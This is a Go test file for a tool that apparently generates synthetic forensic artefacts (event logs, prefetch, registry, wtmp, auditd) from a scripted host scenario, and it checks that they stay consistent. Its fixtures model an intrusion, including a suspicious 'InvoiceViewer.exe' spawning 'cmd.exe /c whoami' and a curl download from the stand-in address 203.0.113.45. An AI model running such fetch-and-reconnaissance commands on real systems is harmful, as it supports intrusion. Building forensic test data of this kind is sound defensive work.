package compile

import (
	"slices"
	"strings"
	"testing"

	"github.com/aoiflux/fsagen/host"
)

// winHost is a playbook with a Windows host block; steps follow.
const winHost = `start: 2026-03-11T09:00:00Z
host:
  name: WS-0417
  domain: CORP
  dns_domain: corp.example
  users: [ { name: clerk } ]
  logons: [ { id: console, user: clerk, start: 2m } ]
  processes:
    - { id: viewer, image: 'C:\Users\clerk\Downloads\InvoiceViewer.exe', logon: console, start: 10m, exit: 25m }
    - { id: shell, image: 'C:\Windows\System32\cmd.exe', command_line: 'cmd.exe /c whoami', parent: viewer, start: 11m, exit: 11m5s }
    - { id: again, image: 'C:\Users\clerk\Downloads\InvoiceViewer.exe', logon: console, start: 30m }
    - { id: task, image: 'C:\Windows\System32\schtasks.exe', user: SYSTEM, start: 5m }
    - { id: late, image: 'C:\Windows\System32\notepad.exe', logon: console, start: 50m }
actors: [ { name: sys, base: Windows }, { name: clerk, base: Users/clerk } ]
steps:
`

// linHost is a playbook with a Linux host block; steps follow.
const linHost = `start: 2026-03-11T22:00:00Z
host:
  os: linux
  name: web-01
  kernel: 6.1.0-18-amd64
  users: [ { name: operator }, { name: svc } ]
  logons:
    - { id: ssh-in, user: operator, source: 203.0.113.45, start: 5m, end: 40m }
    - { id: open, user: operator, start: 6m }
  processes:
    - { id: fetch, image: /usr/bin/curl, argv: [curl, -sO, 'http://203.0.113.45/x'], logon: ssh-in, start: 8m, exit: 8m3s }
actors: [ { name: sys, base: var/log } ]
steps:
`

func step(actor, offset, action string) string {
	return "  - actor: " + actor + "\n    offset: " + offset + "\n    actions:\n      - " + action + "\n"
}

func hasWitness(op Op, record, field, attr string, entities ...string) bool {
	return slices.ContainsFunc(op.Witnesses, func(w host.Witness) bool {
		return w.Record == record && w.Field == field && w.Attr == attr && slices.Equal(w.Entities, entities)
	})
}

// TestHostBindsWindows: every artefact that names a process or logon gets
// the model's values, and the values they share are the same.
func TestHostBindsWindows(t *testing.T) {
	body := winHost +
		step("sys", "40m", `{ action: create, path: System32/winevt/Logs/Security.evtx, evtx: { events: [ { event_id: 4624, logon: console }, { event_id: 4688, process: shell }, { event_id: 4688, process: viewer }, { event_id: 4688, process: task } ] } }`) +
		step("sys", "40m", `{ action: create, path: Prefetch/INVOICEVIEWER.EXE-20897B09.pf, prefetch: { process: again } }`) +
		step("clerk", "40m", `{ action: create, path: Desktop/v.lnk, lnk: { target: 'C:\Users\clerk\Downloads\InvoiceViewer.exe' } }`) +
		step("clerk", "40m", `{ action: create, path: NTUSER.DAT, registry: { userassist: [ { process: again, focus_count: 1 } ] } }`)
	p := mustLoad(t, ModePlaybook, body)
	h := p.Host
	if h.FQDN() != "WS-0417.corp.example" {
		t.Fatalf("host %s", h.FQDN())
	}
	evtx, pf, lnk, reg := p.Ops[0], p.Ops[1], p.Ops[2], p.Ops[3]
	viewer, shell, again, task, console := h.Process("viewer"), h.Process("shell"), h.Process("again"), h.Process("task"), h.Logon("console")

	e := evtx.Evtx
	if e.Computer != "WS-0417.corp.example" || !hasWitness(evtx, "", "Computer", "fqdn", "host") {
		t.Errorf("Computer %q", e.Computer)
	}
	logon := e.Events[0]
	if logon.Data["TargetLogonId"] != hexID(console.LUID) || logon.Data["TargetUserSid"] != h.User("clerk").SID || logon.Data["LogonType"] != "2" ||
		logon.Data["SubjectUserName"] != "WS-0417$" || logon.Data["SubjectDomainName"] != "CORP" || logon.Time != host.Stamp(console.Start) {
		t.Errorf("4624 %v at %s", logon.Data, logon.Time)
	}
	if *logon.ProcessID != int(h.Process(host.RoleLsass).PID) {
		t.Errorf("4624 logged by %d, want lsass", *logon.ProcessID)
	}
	created := e.Events[1]
	if created.Data["NewProcessId"] != hexID(uint64(shell.PID)) || created.Data["ProcessId"] != hexID(uint64(viewer.PID)) ||
		created.Data["ParentProcessName"] != viewer.Image || created.Data["CommandLine"] != "cmd.exe /c whoami" ||
		created.Data["SubjectLogonId"] != hexID(console.LUID) || created.Time != host.Stamp(shell.Start) || *created.ProcessID != 4 {
		t.Errorf("4688 of shell %v at %s, logged by %d", created.Data, created.Time, *created.ProcessID)
	}
	if _, target := created.Data["TargetUserSid"]; target {
		t.Error("a 4688 of a process running as its creator's account records a target")
	}
	if !hasWitness(evtx, "event 1", "NewProcessId", "pid", "process:shell") || !hasWitness(evtx, "event 1", "ProcessId", "ppid", "process:shell") {
		t.Errorf("4688 witnesses %v", evtx.Witnesses)
	}
	// services.exe (SYSTEM) starts task as SYSTEM: no target. explorer
	// (clerk) starts viewer as clerk: no target either.
	if _, target := e.Events[2].Data["TargetUserSid"]; target {
		t.Error("viewer's 4688 records a target")
	}
	if got := e.Events[3].Data; got["SubjectUserSid"] != host.SIDSystem || got["NewProcessId"] != hexID(uint64(task.PID)) || got["MandatoryLabel"] != "S-1-16-16384" {
		t.Errorf("task's 4688 %v", got)
	}

	f := pf.Prefetch
	if f.Executable != viewer.Image || f.RunCount != 2 || !slices.Equal(f.LastRunTimes, []string{host.Stamp(viewer.Start), host.Stamp(again.Start)}) {
		t.Errorf("prefetch %s ran %d times at %v", f.Executable, f.RunCount, f.LastRunTimes)
	}
	if !hasWitness(pf, "", "run_count", "count", "process:viewer", "process:again") {
		t.Errorf("prefetch witnesses %v", pf.Witnesses)
	}
	c := h.Volume('C')
	if len(f.Volumes) != 1 || f.Volumes[0].Serial != c.SerialText() || lnk.Lnk.VolumeSerial != c.SerialText() || lnk.Lnk.MachineID != "WS-0417" {
		t.Errorf("volumes: prefetch %v, lnk %s on %s, C: %s", f.Volumes, lnk.Lnk.VolumeSerial, lnk.Lnk.MachineID, c.SerialText())
	}

	ua := reg.Registry.UserAssist[0]
	if ua.Path != viewer.Image || ua.RunCount != 2 || ua.LastRun != host.Stamp(again.Start) || !hasWitness(reg, "userassist "+viewer.Image, "last_run", "start", "process:again") {
		t.Errorf("userassist %+v", ua)
	}
}

// TestHostBindsLinux: login records and audit events take the logon's and
// the process's values; a boot record takes the host's.
func TestHostBindsLinux(t *testing.T) {
	body := linHost +
		step("sys", "45m", `{ action: create, path: wtmp, utmp: { records: [ { type: boot }, { type: login, logon: ssh-in }, { type: logout, logon: ssh-in }, { type: login, logon: open } ] } }`) +
		step("sys", "45m", `{ action: create, path: audit/audit.log, auditd: { events: [ { type: login, logon: ssh-in }, { type: execve, process: fetch }, { type: auth, user: svc } ] } }`)
	p := mustLoad(t, ModePlaybook, body)
	h := p.Host
	l, fetch := h.Logon("ssh-in"), h.Process("fetch")
	r := p.Ops[0].Utmp.Records
	if r[0].Time != host.Stamp(h.Boot) || r[0].Host != "6.1.0-18-amd64" {
		t.Errorf("boot record %+v", r[0])
	}
	if r[1].Line != "pts/0" || r[1].PID != int(l.Leader.PID) || r[1].Session != int(l.Leader.PID) || r[1].Host != "203.0.113.45" || r[1].User != "operator" || r[1].Time != host.Stamp(l.Start) {
		t.Errorf("login record %+v", r[1])
	}
	if r[2].Time != host.Stamp(l.End) || r[2].PID != r[1].PID || r[3].Line != "pts/1" {
		t.Errorf("logout %+v, second login on %s", r[2], r[3].Line)
	}
	ev := p.Ops[1].Auditd.Events
	if ev[0].PID != int(l.Login.PID) || *ev[0].AUID != 1000 || ev[0].Session != l.Session || ev[0].Terminal != "/dev/pts/0" || ev[0].Exe != "/usr/sbin/sshd" {
		t.Errorf("login event %+v", ev[0])
	}
	if ev[1].PID != int(fetch.PID) || ev[1].PPID != int(l.Shell.PID) || ev[1].Session != l.Session || ev[1].TTY != "pts0" || ev[1].Cwd != "/home/operator" ||
		!slices.Equal(ev[1].Argv, fetch.Argv) || ev[1].Time != host.Stamp(fetch.Start) {
		t.Errorf("execve %+v", ev[1])
	}
	if ev[2].UID == nil || *ev[2].UID != 1001 || !hasWitness(p.Ops[1], "event 2", "uid", "uid", "user:svc") {
		t.Errorf("user_cmd uid %v", ev[2].UID)
	}
}

// TestHostWithoutBlock: a run with no host block still has one host, and
// its artefacts agree on it.
func TestHostWithoutBlock(t *testing.T) {
	const body = "start: 2026-01-01T00:00:00Z\noperations:\n" +
		"  - { action: create, path: a/Security.evtx, evtx: { events: [ { event_id: 4624 } ] } }\n" +
		"  - { action: create, path: b/System.evtx, evtx: { events: [ { event_id: 7045 }, { event_id: 104, provider: Microsoft-Windows-Eventlog } ] } }\n" +
		"  - { action: create, path: c.lnk, lnk: { target: 'D:\\x.exe' } }\n"
	p := mustLoad(t, ModeManifest, body)
	h := p.Host
	if h.OS != host.Windows || !strings.HasPrefix(h.Name, "DESKTOP-") {
		t.Fatalf("default host %s %s", h.OS, h.Name)
	}
	a, b := p.Ops[0].Evtx, p.Ops[1].Evtx
	if a.Computer != h.Name || b.Computer != h.Name {
		t.Errorf("computers %q %q, host %q", a.Computer, b.Computer, h.Name)
	}
	if *a.Events[0].ProcessID != int(h.Process(host.RoleLsass).PID) ||
		*b.Events[0].ProcessID != int(h.Process(host.RoleServices).PID) ||
		*b.Events[1].ProcessID != int(h.Process(host.RoleEventlog).PID) {
		t.Errorf("loggers %d %d %d", *a.Events[0].ProcessID, *b.Events[0].ProcessID, *b.Events[1].ProcessID)
	}
	if l := p.Ops[2].Lnk; l.MachineID != h.NetBIOS() || l.VolumeSerial != h.Volume('D').SerialText() {
		t.Errorf("lnk %s %s", l.MachineID, l.VolumeSerial)
	}
	// What the block gives is kept.
	p = mustLoad(t, ModeManifest, "start: 2026-01-01T00:00:00Z\noperations:\n  - { action: create, path: a/Security.evtx, evtx: { computer: other, events: [ { event_id: 4624, process_id: 9 } ] } }\n")
	if e := p.Ops[0].Evtx; e.Computer != "other" || *e.Events[0].ProcessID != 9 || len(p.Ops[0].Witnesses) != 0 {
		t.Errorf("given values replaced: %s %d %v", e.Computer, *e.Events[0].ProcessID, p.Ops[0].Witnesses)
	}
	// Two runs with one seed build one host.
	if q := mustLoad(t, ModeManifest, body); q.Host.Name != h.Name || q.Host.Volume('D').Serial != h.Volume('D').Serial {
		t.Error("the same seed built two hosts")
	}
}

// TestHostReferenceErrors: a reference that names nothing, names the wrong
// kind of thing, or is contradicted beside it is refused.
func TestHostReferenceErrors(t *testing.T) {
	const sec = "{ action: create, path: System32/winevt/Logs/Security.evtx, evtx: { events: [ %s ] } }"
	evtx := func(ev string) string { return step("sys", "40m", strings.Replace(sec, "%s", ev, 1)) }
	for _, tc := range []struct{ name, body, want string }{
		{"unknown process", evtx("{ event_id: 4688, process: ghost }"), `events[0].process: "ghost" is not a process of the host block`},
		{"unknown logon", evtx("{ event_id: 4624, logon: ghost }"), `events[0].logon: "ghost" is not a logon of the host block`},
		{"process on 4624", evtx("{ event_id: 4624, process: viewer }"), "events[0].process names the process a 4688 records; event 4624 records none"},
		{"logon on 4688", evtx("{ event_id: 4688, logon: console }"), "events[0].logon names the logon a 4624 or 1102 records"},
		{"contradicted", evtx("{ event_id: 4688, process: viewer, data: { NewProcessId: '0x10' } }"), "events[0].data.NewProcessId comes from process viewer; leave it out"},
		{"contradicted time", evtx("{ event_id: 4688, process: viewer, time: '2026-03-11T09:10:00Z' }"), "events[0].time comes from process viewer"},
		{"target on own account", evtx("{ event_id: 4688, process: viewer, data: { TargetUserName: clerk } }"), "events[0].data.TargetUserName: process viewer runs as its creator's account"},
		{"not yet started", evtx("{ event_id: 4688, process: late }"), "late starts at 2026-03-11T09:50:00Z, after this file is written"},
		{"no creator", evtx("{ event_id: 4688, process: system }"), "system has no creator for a 4688 to record"},
		{"cleared while logged off", evtx("{ event_id: 1102, logon: console, time: '2026-03-11T09:01:00Z' }"), "logon console is not in progress at 2026-03-11T09:01:00Z"},
		{"linux artefact", step("sys", "40m", "{ action: create, path: audit.log, auditd: { events: [ { type: execve, process: viewer } ] } }"), "events[0].process: a linux artefact names processes and logons of a linux host; this host is windows"},
		{"prefetch contradicted", step("sys", "40m", "{ action: create, path: Prefetch/INVOICEVIEWER.EXE-20897B09.pf, prefetch: { process: again, run_count: 3 } }"), "prefetch.run_count comes from process again"},
		{"userassist not from explorer", step("clerk", "40m", "{ action: create, path: NTUSER.DAT, registry: { userassist: [ { process: shell } ] } }"), "UserAssist records programs Explorer started; shell's parent is viewer"},
		{"userassist contradicted", step("clerk", "40m", "{ action: create, path: NTUSER.DAT, registry: { userassist: [ { process: again, run_count: 2 } ] } }"), "userassist[0].run_count comes from process again"},
	} {
		t.Run(tc.name, func(t *testing.T) { mustFail(t, ModePlaybook, winHost+tc.body, tc.want) })
	}

	for _, tc := range []struct{ name, body, want string }{
		{"logon on boot", step("sys", "45m", "{ action: create, path: wtmp, utmp: { records: [ { type: boot, logon: ssh-in } ] } }"), "records[0].logon names the logon a login or logout records; a boot records none"},
		{"logout before logoff", step("sys", "30m", "{ action: create, path: wtmp, utmp: { records: [ { type: logout, logon: ssh-in } ] } }"), "records[0]: logon ssh-in has not ended when this file is written"},
		{"logout never", step("sys", "45m", "{ action: create, path: wtmp, utmp: { records: [ { type: logout, logon: open } ] } }"), "logon open has not ended"},
		{"utmp contradicted", step("sys", "45m", "{ action: create, path: wtmp, utmp: { records: [ { type: login, logon: ssh-in, line: pts/3 } ] } }"), "records[0].line comes from logon ssh-in"},
		{"process on login", step("sys", "45m", "{ action: create, path: audit.log, auditd: { events: [ { type: login, process: fetch } ] } }"), "events[0].process names the program an execve runs; a login runs none"},
		{"logon on execve", step("sys", "45m", "{ action: create, path: audit.log, auditd: { events: [ { type: execve, logon: ssh-in } ] } }"), "events[0].logon names the logon an auth, login or session_start records"},
		{"auditd contradicted", step("sys", "45m", "{ action: create, path: audit.log, auditd: { events: [ { type: execve, process: fetch, pid: 5 } ] } }"), "events[0].pid comes from process fetch"},
		{"login time contradicted", step("sys", "45m", "{ action: create, path: audit.log, auditd: { events: [ { type: login, logon: ssh-in, time: '2026-03-11T22:05:00Z' } ] } }"), "events[0].time comes from logon ssh-in"},
		{"windows artefact", step("sys", "45m", "{ action: create, path: Security.evtx, evtx: { events: [ { event_id: 4624, logon: ssh-in } ] } }"), "a windows artefact names processes and logons of a windows host; this host is linux"},
	} {
		t.Run(tc.name, func(t *testing.T) { mustFail(t, ModePlaybook, linHost+tc.body, tc.want) })
	}
}

// TestHostBlockErrors: a host block's problem is reported at its key.
func TestHostBlockErrors(t *testing.T) {
	body := strings.Replace(winHost, "{ id: console, user: clerk, start: 2m }", "{ id: console, user: nobody, start: 2m }", 1) +
		step("sys", "40m", "{ action: create, path: a.txt }")
	mustFail(t, ModePlaybook, body, `input.yaml:7:28: host.logons[0].user: "nobody" is not a listed account`)
	mustFail(t, ModePlaybook, "start: 2026-03-11T09:00:00Z\nhost: { boot: 1h }\nactors: [ { name: u, base: home } ]\nsteps:\n"+step("u", "1m", "{ action: create, path: a }"),
		"input.yaml:2:9: host.boot", "after the scenario starts")
	// A manifest without a start measures from its earliest operation; a
	// duration then has nothing to count from.
	mustFail(t, ModeManifest, "host: { boot: -1h }\noperations:\n  - { action: create, path: a, mtime: 2026-01-01T00:00:00Z }\n",
		"is a duration from the start, and there is no start")
	p := mustLoad(t, ModeManifest, "host: { boot: '2025-12-31T20:00:00Z' }\noperations:\n  - { action: create, path: a, mtime: 2026-01-01T00:00:00Z }\n")
	if got := host.Stamp(p.Host.Boot); got != "2025-12-31T20:00:00Z" {
		t.Errorf("boot %s", got)
	}
}
